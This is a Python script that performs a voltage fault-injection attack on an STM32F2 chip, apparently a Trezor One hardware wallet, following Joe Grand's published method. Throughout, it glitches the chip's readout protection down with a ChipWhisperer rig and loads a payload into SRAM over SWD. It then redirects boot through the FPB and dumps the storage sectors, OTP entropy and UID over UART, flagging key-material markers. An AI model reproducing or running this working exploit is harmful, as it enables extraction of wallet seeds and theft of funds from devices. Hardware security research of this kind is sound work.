#!/usr/bin/env python
"""fpb_jg_dump.py - Joe Grand's STM32F2 FPB flash-dump, ported to OUR rig.

Faithful port of github.com/joegrand/stm32-fault-injection notebook 3b (the real
Trezor One method) to the CW-Lite + VCAP-rise anchor + ST-Link, using HIS proven
payload_f2.bin. The flash data comes out over the PAYLOAD's OWN USART1 (PA9/PA10),
so the dead BOOT1 / ST-bootloader problem is irrelevant, and the flash read is done
by CPU code with the DEBUGGER CLOSED (which is why it doesn't hardfault like our
earlier SWD/stub attempts).

Flow:
  1. Downgrade glitch (our proven VCAP-anchor, por frame, lp) -> RDP1 (SWD opens).
  2. SWD: write payload_f2.bin to SRAM 0x20000000; verify.
  3. SWD: SYSRESETREQ with BOOT0 HIGH -> SRAM-boot runs payload _stage1, which ARMS
     THE FPB (remaps the reset vector to _stage2). Verify FP_CTRL enabled. (warm
     reset keeps the glitched RDP1; FPB + SRAM survive it.)
  4. RELEASE the debugger fully (close swd + usb-reset ST-Link) so flash reads are
     permitted.
  5. BOOT0 LOW + NRST pulse (tio4) -> flash-boot -> FPB redirects reset PC into
     _stage2 (runs in flash-boot context) -> USART command loop.
  6. UART: 0x55 autobaud -> greeting; then CMD_READCRC (0x04) to dump storage/OTP/UID.

Env: EXT_MIN(19200) EXT_MAX(19450) REPEAT(11) OFF_MS(200) MAXSHOTS(6000)
"""
import os, sys, time, struct, gc, glob, fcntl, zlib
import chipwhisperer as cw
import serial, swd
try: import vxi11
except Exception: vxi11=None
from serialfind import find_ftdi

# ---- tio1 / tio2 are on the UART lines since 2026-12-01 12:25 (owner: "i put tio1 on the rx and tio2 is on the tx") ----
# Inputs only. A script that drives them would fight the FTDI or the chip; about sixty older scripts still set them
# as BOOT0/BOOT1 (tio1 = True / False). This guard turns that into an error at the line that tries it. Every script
# that imports this module (nearly all of them) gets it.
try:
    import chipwhisperer.capture.scopes.cwhardware.ChipWhispererExtra as _CWX
    def _uart_line_guard(name):
        prop=getattr(_CWX.GPIOSettings,name)
        def setter(self,mode):
            if mode!='high_z':
                raise RuntimeError(f'scope.io.{name} is on a UART line since 2026-12-01: inputs only ("high_z"). Refusing {mode!r}.')
            prop.fset(self,mode)
        setattr(_CWX.GPIOSettings,name,property(prop.fget,setter,prop.fdel,prop.__doc__))
    for _n in ('tio1','tio2'): _uart_line_guard(_n)
except Exception as _e:
    print(f'[!] could not install the tio1/tio2 input-only guard: {type(_e).__name__}: {_e}',flush=True)

HERE=os.path.dirname(os.path.abspath(__file__))
PAYLOAD=os.path.join(HERE,'bin','payload_f2.bin')
SRAM=0x20000000; OPTCR=0x40023C14; FP_CTRL=0xE0002000
EXT_MIN=int(os.environ.get('EXT_MIN','19700')); EXT_MAX=int(os.environ.get('EXT_MAX','20500'))  # VCAP@0.6V anchor: land confirmed 20100 (2026-11-30)
REPEAT=int(os.environ.get('REPEAT','11')); OFF_MS=float(os.environ.get('OFF_MS','200'))
MAXSHOTS=int(os.environ.get('MAXSHOTS','6000')); NRST='tio4'
CMD_READCRC=0x04

# ---- stage-dependent mux feed control via the Pico EN line ----
#   feed CUT  (EN high) -> VCAP drops on power-off -> CLEAN POR for the downgrade glitch
#   feed HELD (EN low)  -> VCAP holds ~1.16V through the blip -> SRAM REMANENCE (cap replacement)
USE_FEED = os.environ.get('USE_FEED','1')=='1'
USE_SIGLENT = os.environ.get('USE_SIGLENT','1')=='1'   # Siglent TRIG OUT -> tio3 anchor (nRST/VCAP edge)
SIG_IP = os.environ.get('SIG_IP','10.11.13.220')
_sig=None
def _sigdev():
    global _sig
    if _sig is None:
        if vxi11 is None: raise SystemExit('[!] USE_SIGLENT but python-vxi11 missing')
        _sig=vxi11.Instrument(SIG_IP)
        _sig.write('C1:TRA ON'); _sig.write('C1:VDIV 500MV'); _sig.write('C1:CPL D1M'); _sig.write('C1:OFST -1V')
        _sig.write('C2:TRA ON'); _sig.write('C2:VDIV 1V');    _sig.write('C2:CPL D1M'); _sig.write('C2:OFST -1.65V')
        _sig.write('TDIV 200US')
    return _sig
def sig_anchor(src):
    # 'vcap' = C1 rising @0.6V (POR downgrade); 'nrst' = C2 rising @1.5V (feed-held re-glitch)
    if not USE_SIGLENT: return
    s=_sigdev()
    ch,want = ('C1',0.6) if src=='vcap' else ('C2',1.5)
    s.write(f'{ch}:TRSL POS'); s.write(f'TRSE EDGE,SR,{ch},HT,OFF'); s.write(f'{ch}:TRLV {want}V')
    time.sleep(0.2)
    # read back TRLV - the bare/again-documented silent no-op leaves it at 0V -> anchor never fires
    try: got=float(s.ask(f'{ch}:TRLV?').strip().split()[-1].rstrip('V'))
    except Exception: got=None
    if got is None or abs(got-want)>0.1:
        raise SystemExit(f'[!] Siglent {ch}:TRLV set {want}V but read back {got} -> trigger level wrong, abort')
    print(f'[.] Siglent anchor = {src} {ch}@{got}V ({s.ask("TRSE?").strip()})',flush=True)
def sig_arm():
    # re-arm SINGLE each shot so TRIG OUT fires exactly once on the next edge
    if not USE_SIGLENT: return
    _sigdev().write('TRMD SINGLE'); time.sleep(0.09)
_pser=None
def _pico():
    global _pser
    if _pser is not None: return _pser
    import subprocess
    for p in sorted(glob.glob('/dev/ttyACM*')):
        vv=subprocess.run(['bash','-c',f'udevadm info -q property -n {p} 2>/dev/null|grep -i ID_VENDOR_ID'],
                          capture_output=True,text=True).stdout
        if '2e8a' in vv.lower():
            _pser=serial.Serial(p,115200,timeout=0.6); time.sleep(0.3)
            _pser.reset_input_buffer(); _pser.write(b'm'); time.sleep(0.15)
            ack=_pser.read_until(bytes([10])).strip()
            if b'MODE=MAN' not in ack:                 # must confirm MANUAL or '1'/'0' are meaningless
                raise SystemExit(f'[!] feed(): Pico did not enter MANUAL (ack={ack!r}) - abort')
            return _pser
    raise SystemExit('[!] feed(): Pico not found - abort (dump depends on known feed state)')
def feed(cut):
    if not USE_FEED: return
    s=_pico()
    s.reset_input_buffer(); s.write(b'1' if cut else b'0'); s.flush(); time.sleep(0.12)
    ack=s.read_until(bytes([10])).strip(); want=b'EN=1' if cut else b'EN=0'
    if want not in ack:                               # a silent/empty ack would read as success otherwise
        raise SystemExit(f"[!] feed({'CUT' if cut else 'HELD'}): bad ack {ack!r} - abort")
    print(f"[.] feed {'CUT (EN high, clean POR)' if cut else 'HELD (EN low, SRAM hold)'} -> "
          f"{ack.decode(errors='replace')}",flush=True)
def boot0(high):
    # BOOT0 via the Pico (USB-powered): HOLDS through the blip, unlike the CW tio1 which
    # drooped to 0V and recovered slowly -> flash-boot instead of SRAM-boot.
    if not USE_FEED: return
    s=_pico()
    s.reset_input_buffer(); s.write(b'H' if high else b'L'); s.flush(); time.sleep(0.1)
    ack=s.read_until(bytes([10])).strip(); want=b'B0=1' if high else b'B0=0'
    if want not in ack:
        raise SystemExit(f"[!] boot0({'HIGH' if high else 'LOW'}): bad ack {ack!r} - abort")
    print(f"[.] BOOT0 {'HIGH (SRAM boot)' if high else 'LOW (flash boot)'} -> {ack.decode(errors='replace')}",flush=True)
def boot1(high):
    # BOOT1 via the Pico GP13 (USB-powered, holds through the blip). Mirrors boot0().
    #   BOOT0 high + BOOT1 HIGH  = SRAM boot (Grand stage1/stage4 need this)
    #   BOOT0 high + BOOT1 LOW   = system bootloader
    # NOTE: only effective once the physical GP13 -> PB2/pad 28 wire is moved OFF the board
    # jumper. While the jumper is in, pad 28 is governed by the jumper, not GP13.
    if not USE_FEED: return
    s=_pico()
    s.reset_input_buffer(); s.write(b'J' if high else b'K'); s.flush(); time.sleep(0.1)
    ack=s.read_until(bytes([10])).strip(); want=b'B1=1' if high else b'B1=0'
    if want not in ack:
        raise SystemExit(f"[!] boot1({'HIGH' if high else 'LOW'}): bad ack {ack!r} - abort")
    print(f"[.] BOOT1 {'HIGH (SRAM boot)' if high else 'LOW (bootloader)'} -> {ack.decode(errors='replace')}",flush=True)

# --- in-situ BOOT1 (PB2) readback over SWD -------------------------------------------
#   Only possible while the DP is OPEN (after a downgrade land -> RDP1). At RDP2 the DP
#   is fused off and PB2 cannot be read at all. Enables the GPIOB clock then samples
#   GPIOB_IDR bit2. Call right after land_rdp1() to measure BOOT1 IN the attack context.
RCC_AHB1ENR=0x40023830; GPIOB_MODER=0x40020400; GPIOB_PUPDR=0x4002040C; GPIOB_IDR=0x40020410
def read_boot1():
    if _dev is None: print('[!] read_boot1: no SWD device (DP closed/RDP2) - skip',flush=True); return None
    try:
        _dev.set_mem32(RCC_AHB1ENR, _dev.get_mem32(RCC_AHB1ENR)|(1<<1)); time.sleep(0.01)
        mode=(_dev.get_mem32(GPIOB_MODER)>>4)&3; pupd=(_dev.get_mem32(GPIOB_PUPDR)>>4)&3
        vals=[(_dev.get_mem32(GPIOB_IDR)>>2)&1 for _ in range(6)]
        lvl='LOW(0)' if set(vals)=={0} else 'HIGH(1)' if set(vals)=={1} else 'UNSTABLE'
        print(f'[.] BOOT1(PB2) in-situ: IDR bit2={vals} -> {lvl}  '
              f'(MODER={mode}{"=INPUT" if mode==0 else ""} PUPDR={pupd})',flush=True)
        return lvl
    except Exception as e:
        print(f'[!] read_boot1 failed: {type(e).__name__}: {e}',flush=True); return None

# storage sectors + OTP entropy block3 + UID (Joe Grand's F2 notebook targets)
REGIONS=[('storage_s2',0x08008000,0x4000),
         ('storage_s3',0x0800C000,0x4000),
         ('otp',        0x1FFF7860,32),
         ('uid',        0x1FFF7A10,12)]

def usbreset_stlink():
    RST=(ord('U')<<8)|20
    for d in glob.glob('/sys/bus/usb/devices/*'):
        try:
            if open(d+'/idVendor').read().strip()=='0483' and open(d+'/idProduct').read().strip()=='3748':
                bb=int(open(d+'/busnum').read()); n=int(open(d+'/devnum').read())
                fd=os.open(f'/dev/bus/usb/{bb:03d}/{n:03d}',os.O_WRONLY); fcntl.ioctl(fd,RST,0); os.close(fd); return
        except OSError: pass

_dev=None
def swd_try():
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); time.sleep(0.03)
    try: _dev=swd.Swd(); return _dev
    except Exception: _dev=None; return None
def swd_open(tries=12):
    for i in range(tries):
        if swd_try() is not None: return _dev
        if i in (5,9): usbreset_stlink(); time.sleep(1.0)
        else: time.sleep(0.3)
    raise SystemExit('SWD down')
def swd_release():
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); usbreset_stlink(); time.sleep(1.3)   # fully detach the DP
def rdp_of(): return (_dev.get_mem32(OPTCR)>>8)&0xff
def sysreset():
    _dev.set_mem32(0xE000EDFC,0); _dev.set_mem32(0xE000EDF0,0xA05F0000); _dev.set_mem32(0xE000ED0C,0x05FA0004)
def rdreg(n):
    _dev.set_mem32(0xE000EDF4,n)
    for _ in range(60):
        if _dev.get_mem32(0xE000EDF0)&(1<<16): break
        time.sleep(0.002)
    return _dev.get_mem32(0xE000EDF8)

def land_rdp1(scope):
    g=scope.glitch
    sig_anchor('vcap')                          # Siglent triggers on VCAP-rise -> TRIG OUT -> tio3
    ntrig=0                                     # how many shots actually fired the anchor
    for shot in range(1,MAXSHOTS+1):
        ext=EXT_MIN+((shot-1)%(EXT_MAX-EXT_MIN+1))
        setattr(scope.io,NRST,'high_z'); scope.io.target_pwr=False; time.sleep(OFF_MS/1000.)
        sig_arm()                               # re-arm Siglent SINGLE so TRIG OUT fires on this POR
        g.ext_offset=ext; scope.arm(); scope.io.target_pwr=True
        try:
            if not scope.capture(): ntrig+=1    # capture()==False -> trigger fired
        except Exception: pass
        time.sleep(0.03)
        rdp=None
        if swd_try() is not None:
            try: rdp=rdp_of()
            except Exception: rdp=None
        if rdp==0xff:
            print(f'[+] RDP1 LANDED shot#{shot} ext={ext} ({ext/100:.2f}us) trig={ntrig}/{shot}',flush=True); return
        if shot%50==0: print(f'    ...{shot} shots  trig={ntrig}/{shot}',flush=True)
    raise SystemExit(f'did not land RDP1 (trig={ntrig}/{MAXSHOTS} fired)')

# ---- UART command protocol (payload stage2) ----
def ser_open():
    return serial.Serial(find_ftdi(),115200,bytesize=8,parity='E',stopbits=1,timeout=1.0)
def read_crc(ser, addr, length):
    cmd=bytes([CMD_READCRC])+struct.pack('<I',addr)+struct.pack('<I',length)
    ser.reset_input_buffer(); ser.write(cmd); ser.flush()
    echo=ser.read(8)
    if len(echo)!=8: raise AssertionError(f'echo {len(echo)}')
    ra,rl=struct.unpack('<I',echo[0:4])[0],struct.unpack('<I',echo[4:8])[0]
    if ra!=addr or rl!=length: raise AssertionError(f'echo mismatch {ra:#x}/{rl:#x}')
    data=ser.read(length)
    if len(data)!=length: raise AssertionError(f'data {len(data)}')
    rc=ser.read(4)
    if len(rc)!=4: raise AssertionError('crc short')
    if struct.unpack('<I',rc)[0]!=zlib.crc32(data): raise AssertionError('crc mismatch')
    return data
def read_retry(ser, addr, size, timeout=10):
    t0=time.monotonic()
    while True:
        try: return read_crc(ser,addr,size)
        except AssertionError:
            if time.monotonic()-t0>timeout: raise TimeoutError(f'read {addr:#x}')
            time.sleep(0.01)
def read_data(ser, addr, length, block=256):
    out=bytearray()
    off=0
    while off<length:
        c=min(block,length-off); out+=read_retry(ser,addr+off,c); off+=c
    return bytes(out)

def main():
    payload=open(PAYLOAD,'rb').read()
    cap_marker='/tmp/opencode/CAPS_ON'
    try: os.remove(cap_marker)          # stale marker from a previous run
    except OSError: pass
    print(f'[+] payload_f2.bin {len(payload)}B  regions: '+', '.join(f'{n}@{a:#x}' for n,a,l in REGIONS),flush=True)
    scope=cw.scope(); scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try:
        scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1='high_z'; scope.io.tio2='high_z'; setattr(scope.io,NRST,'high_z')   # tio1/tio2 are on the UART lines since 2026-12-01: inputs only
    scope.io.target_pwr=True; time.sleep(0.3)

    # (1) downgrade glitch -> RDP1
    feed(cut=True)                       # feed CUT -> VCAP drops -> clean POR for the downgrade
    boot0(high=True)                     # BOOT0 HIGH (Pico-held) through downgrade + blip -> SRAM boot
    print('[.] (1) downgrade glitch -> RDP1 ...',flush=True)
    land_rdp1(scope)
    read_boot1()                         # in-situ BOOT1(PB2) measurement (DP open @ RDP1)
    # (2) load payload to SRAM via SWD
    for i in range(0,len(payload),4):
        _dev.set_mem32(SRAM+i, struct.unpack('<I', payload[i:i+4].ljust(4,b'\0'))[0])
    # verify
    rb=b''.join(struct.pack('<I',_dev.get_mem32(SRAM+i)) for i in range(0,len(payload),4))[:len(payload)]
    print(f'[+] (2) payload loaded @0x20000000  verify={"OK" if rb==payload else "MISMATCH"}',flush=True)
    if rb!=payload: print('[!] payload verify failed'); return
    # (3) SYSRESETREQ with BOOT0 high -> SRAM-boot runs _stage1 -> arms FPB
    scope.io.tio1='high_z'                # tio1 is on the UART RX line since 2026-12-01 12:25: never driven
    sysreset(); swd_open(); time.sleep(0.1)
    fpc=_dev.get_mem32(FP_CTRL); rdp=rdp_of()
    print(f'[+] (3) stage1 ran: FP_CTRL=0x{fpc:08x} (EN={fpc&1})  RDP=0x{rdp:02x}',flush=True)
    if not (fpc&1 and rdp==0xff):
        print('[!] FPB not armed / RDP lost - abort'); return
    # (3.5) BENCH PAUSE - fit the VCAP CAP JUMPERS NOW (user's plan, 2026-11-16):
    #       power is held, so SRAM, the RDP1 latch and the FPB all stay live.
    #       Caps fitted here give SRAM remanence through the downgrade2 power
    #       blips (Grand's flow). Resume on the CAPS_ON marker file.
    if USE_FEED:
        # the external feed replaces the cap jumpers: switch to feed HELD so VCAP
        # stays up through the downgrade-2 blip and SRAM survives.
        feed(cut=False)                  # EN low -> VCAP holds ~1.16V -> SRAM remanence
        print('[.] feed HELD as SRAM hold (cap jumpers not needed) - continuing',flush=True)
    else:
        print('\n' + '='*66, flush=True)
        print('>>> BENCH: FIT THE CAP JUMPERS NOW (power held) <<<', flush=True)
        print('>>> then create /tmp/opencode/CAPS_ON to resume  <<<', flush=True)
        print('='*66 + '\n', flush=True)
        t0=time.time()
        while not os.path.exists(cap_marker):
            time.sleep(2)
            if time.time()-t0>1800:
                print('[!] 30min timeout - proceeding WITHOUT caps',flush=True); break
        print('[.] caps marker seen (or timeout) - continuing',flush=True)
    # (4) GRAND'S downgrade2 (faithful): a brief power BLIP (his rig: 1.5ms)
    #     with the SAME glitch re-applied, BOOT0 high. The payload rides through
    #     the blip in SRAM; the chip re-boots; dead-BOOT1 => SRAM boot => payload
    #     stage1 executes DIRECTLY on this glitched boot (arms FPB + greets on
    #     UART - his success oracle, >5 bytes back). This second glitched boot is
    #     what his flash reads ride on: flash-boot after it sees RDP1 access.
    #     Clear DEBUGEN cleanly first (jlink.close() equivalent), never touch
    #     SWD again after this point.
    print('[.] (4) downgrade2: blip + same-glitch loop until stage1 greets ...',flush=True)
    _dev.set_mem32(0xE000EDFC,0)             # DEMCR = 0 (no vector catch)
    _dev.set_mem32(0xE000EDF0,0xA05F0000)    # DHCSR: clear C_DEBUGEN with DBGKEY
    time.sleep(0.02)
    swd_release()
    ser=ser_open(); ser.timeout=0.12       # fast 0x55 greet probes; restored to 1.0 before the dump reads
    REPEAT2=int(os.environ.get('G_REPEAT2',str(REPEAT)))   # blip re-glitch strength (0 = NO re-glitch)
    g.repeat=max(REPEAT2,1)
    E2MIN=int(os.environ.get('G_EXT2_MIN',str(EXT_MIN)))   # re-glitch window: with the feed HELD, VCAP
    E2MAX=int(os.environ.get('G_EXT2_MAX',str(EXT_MAX)))   # is already up -> real window is early (~19000-20000)
    _span=E2MAX-E2MIN+1
    SHOTS2=max(int(os.environ.get('G_SHOTS2','120')), _span)   # >= span so one full pass covers the window
    if E2MIN==EXT_MIN and E2MAX==EXT_MAX:
        print('[!] WARNING: re-glitch window == land window. With USE_FEED the feed-held VCAP is '
              'already up -> set G_EXT2_MIN/MAX to the EARLY window (~19000-20100), not 133k.',flush=True)
    print(f'[.] blip re-glitch: window {E2MIN}-{E2MAX} (span {_span}), {SHOTS2} shots/blip, '
          f'repeat={REPEAT2}{" = NONE" if REPEAT2==0 else ""}',flush=True)
    scope.io.tio1='high_z'                 # tio1 is on the UART RX line since 2026-12-01 12:25: never driven (BOOT0 is the Pico's)
    landed=False; best=b''
    _blips=[float(x)/1000. for x in os.environ.get('G_BLIPS','1.5,3,5,10,20,30').split(',') if x.strip()]
    for blip in _blips:
        ntrig=0
        for shot in range(1,SHOTS2+1):
            ext=E2MIN+((shot-1)%(E2MAX-E2MIN+1))
            setattr(scope.io,NRST,'high_z')
            scope.io.target_pwr=False; time.sleep(blip)
            if REPEAT2>0:
                g.ext_offset=ext; scope.arm()      # re-glitch during the reboot (skipped if G_REPEAT2=0)
            scope.io.target_pwr=True
            try:
                if REPEAT2>0 and not scope.capture(): ntrig+=1   # False = trigger fired
            except Exception: pass
            time.sleep(0.25)
            greet=b''
            for _ in range(4):
                ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush(); time.sleep(0.05)
                greet+=ser.read(64)
                if b'stage 1' in greet: break
            if len(greet)>len(best): best=greet
            if b'stage 1' in greet:
                print(f'[+] *** STAGE1 ALIVE *** blip={blip*1000:.1f}ms shot#{shot} '
                      f'ext={ext} trig={ntrig}/{shot} greet={greet!r}',flush=True)
                landed=True; break
        print(f'    blip {blip*1000:.1f}ms: trig {ntrig}/{SHOTS2}, best={best!r}',flush=True)
        if landed: break
    if not landed:
        print('[!] stage1 never greeted. With feed HELD, SRAM loss is the LEAST likely cause. '
              'Check in order: (1) re-glitch window - feed-held VCAP is already up, so the real '
              'window is ~19000-20000 (set G_EXT2_MIN/MAX), NOT 133k; (2) G_REPEAT2 depth; '
              '(3) does the blip POR-reset at all (scope NRST pin 7).',flush=True)
        boot0(high=True); return   # restore BOOT0 HIGH via Pico GP12 (tio1 is disconnected)
    # (5) BOOT0 LOW + NRST -> flash-boot -> FPB redirect -> stage2 -> UART
    print('[.] (5) flash-boot into stage2 (BOOT0 low + NRST) ...',flush=True)
    boot0(high=False)                    # BOOT0 LOW (Pico) -> flash boot -> FPB redirect -> stage2
    scope.io.tio1='high_z'                # tio1 is on the UART RX line since 2026-12-01 12:25: never driven
    setattr(scope.io,NRST,'gpio_low'); time.sleep(0.05); setattr(scope.io,NRST,'high_z'); time.sleep(0.3)
    greet=b''
    for _ in range(12):
        ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush(); time.sleep(0.08)
        greet=ser.read(64)
        if b'stage 2' in greet: break
    print(f'[+] stage2 greeting: {greet!r}',flush=True)
    if b'stage 2' not in greet:
        print(f'[!] stage2 did not greet (last {greet!r}). BOOT0 low=safe; inspect.',flush=True)
        boot0(high=True); return   # restore BOOT0 HIGH via Pico GP12 (tio1 is disconnected)
    # (6) dump the target regions over UART
    ser.timeout=1.0                        # restore full timeout - 256B data reads need it
    os.makedirs(os.path.join(HERE,'dumps'),exist_ok=True)
    for name,addr,length in REGIONS:
        try:
            data=read_data(ser,addr,length)
            if name=='uid':
                data=b''.join(reversed([data[i:i+4] for i in range(0,12,4)]))  # Trezor One reversal
            fp=os.path.join(HERE,'dumps',f'jg_{name}_{addr:08x}.bin'); open(fp,'wb').write(data)
            nonff=sum(1 for b in data if b!=0xFF)
            mk=data.find(b'\x02\x00\x3c\x00')
            print(f'[+] {name} @0x{addr:08x} {length}B non-FF={nonff} -> {fp}'
                  + (f'  KEYMAT marker 02 00 3C 00 @+0x{mk:x}!' if mk>=0 else ''),flush=True)
        except Exception as e:
            print(f'[!] {name} @0x{addr:08x} failed: {e}',flush=True)
    boot0(high=True)   # restore BOOT0 HIGH via Pico GP12 (tio1 is disconnected -> would leave BOOT0 LOW = flash boot)
    print('[.] done. (BOOT0 restored HIGH via Pico GP12 - not flash-boot.)',flush=True)

if __name__=='__main__':
    main()
